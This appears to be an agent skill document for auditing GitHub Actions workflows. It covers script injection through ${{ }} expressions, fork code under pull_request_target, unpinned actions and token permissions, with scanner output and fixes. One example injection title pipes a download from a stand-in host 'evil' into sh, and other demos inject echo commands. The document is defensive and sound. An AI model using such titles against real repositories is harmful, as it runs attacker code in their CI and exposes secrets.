---
name: gha-workflow-injection-audit
description: Use when GitHub Actions workflows need a security review - script injection through ${{ }} expressions, pull_request_target running fork code, third-party actions on movable tags, or an over-privileged GITHUB_TOKEN.
---

# GitHub Actions Injection Audit

Scans workflow files for the ways a stranger can run commands in a repository's CI by
opening an issue, a comment or a pull request. Two rules are easy to get wrong in review:

- **Quotes do not protect `${{ }}`.** GitHub pastes the text into the script *before* the
  shell starts, so a title of `a"; curl evil | sh; echo "` closes the quote and runs. Even
  an expression inside a `#` comment is pasted.
- **`env:` helps only if the shell reads the variable.** `"$TITLE"` is safe.
  `"${{ env.TITLE }}"` pastes the same text again and is still an injection.

## When to use

- Reviewing a workflow that runs on `issue_comment`, `issues`, `pull_request_target` or
  `workflow_run`.
- Before making a private repository public, since anyone can then trigger those events.
- After a third-party action was compromised, to list what is not pinned to a commit.

Not for: finding secrets in files or logs (`log-redaction-scan`), other CI systems, or the code
inside the actions you use.

## Inputs

- A repository root (reads `.github/workflows/`), or one or more workflow or `action.yml` files.
- `--min high|medium|low`: lowest level to report (default `low`). `--json` for machine output.

## Steps

1. Run `python3 scripts/gha_audit.py /path/to/repo`.
2. Fix `HIGH injection`: move the expression to `env:` and read it as `"$NAME"`. In
   `actions/github-script`, read `process.env.NAME` or `context.payload` instead.
3. Fix `HIGH untrusted-checkout`: split the workflow. Build the pull request under
   `pull_request`, which has no secrets for forks. Publish results in a second workflow that
   never runs files from the pull request. Even `npm ci` runs its scripts.
4. Fix `unpinned`: find the commit of the tag you use and keep the tag as a comment:

   ```bash
   gh api repos/OWNER/REPO/commits/v2 --jq .sha
   ```

5. Fix `permissions`: add a top-level `permissions:` block with `contents: read`, and give single jobs more
   where needed.
6. Repeat step 1. Use `--min medium` as a CI check so that new findings fail the build.

| Level | Meaning |
| --- | --- |
| HIGH | A stranger can reach it, and the job has the repository's token or secrets |
| MEDIUM | Needs a pull request without secrets, a repository member, or a compromised action |
| LOW | Makes another problem worse |

## Expected output

One line per finding, `file:line: LEVEL rule: message`, with the highest level first in each
file, then a count. Exit status 0 when there are no findings, 1 when there are, 2 on bad input.

## Worked example

`examples/.github/workflows/triage.yml` has all four problems:

```bash
$ python3 scripts/gha_audit.py examples
examples/.github/workflows/triage.yml:13: HIGH untrusted-checkout: checks out pull request code (runs on issue_comment, pull_request_target)
examples/.github/workflows/triage.yml:19: HIGH injection: github.event.pull_request.title is pasted into run: before it runs (runs on issue_comment, pull_request_target)
examples/.github/workflows/triage.yml:20: HIGH injection: env.TITLE (= github.event.pull_request.title) is pasted into run: before it runs (runs on issue_comment, pull_request_target)
examples/.github/workflows/triage.yml:23: MEDIUM unpinned: some-org/label-bot@v2 is a movable tag or branch, pin the 40-character commit
examples/.github/workflows/triage.yml:7: LOW permissions: no permissions: block, the token gets the repository default
1 file(s), 5 finding(s)
$ echo $?
1
```

Lines 21 and 22 are not reported: `"$TITLE"` is read by the shell, and a pull request number
cannot contain commands. What the shell receives on line 19 for a hostile title, compared with
the safe form:

```bash
$ T='a"; echo INJECTED; echo "b'
$ printf 'echo "PR: %s"\n' "$T" | bash
PR: a
INJECTED
b
$ T="$T" bash -c 'echo "PR: $T"'
PR: a"; echo INJECTED; echo "b
```

The corrected workflow is clean:

```bash
$ python3 scripts/gha_audit.py examples/triage-fixed.yml
1 file(s), 0 finding(s)
```

## Failure cases

- **Finding on a job that has a guard** (`if: github.actor == ...`, a required label, an
  environment with reviewers): the scanner does not read guards. Check that the guard cannot be
  passed first and the code changed afterwards. A label stays on the pull request when new
  commits are pushed.
- **Untrusted text through a step output** (`${{ steps.x.outputs.title }}`) or an `inputs.*`
  value is not followed. Search for `outputs.` in `run:` blocks and check where it is written.
- **`workflow_call`** is treated as reachable by strangers, because the callers are unknown. If
  every caller runs only on `push`, the finding is less serious.
- **`actions/*` and `github/*` on tags** are not reported. Pin them too if your policy asks for it.
- **YAML aliases (`*name`)** are checked once, where the anchor is defined.
- **A pinned commit from a fork**: GitHub also resolves commits that exist only in a fork of the
  action. Take the hash from the `gh api` command above, not from a pull request text.
- **`no workflow files found`**: the path is not a repository root. Pass the files directly.

## Verify

```bash
python3 scripts/gha_audit.py --self-test
```

It checks quoted, multi-line, commented and `env.` expressions, safe contexts such as numbers
and `contains()`, trigger lists in every YAML layout, and pinning. After the fix, open a pull
request titled `test"; echo INJECTED; echo "` in a private copy of the repository: the job log
must show the title as text, with no separate `INJECTED` line.
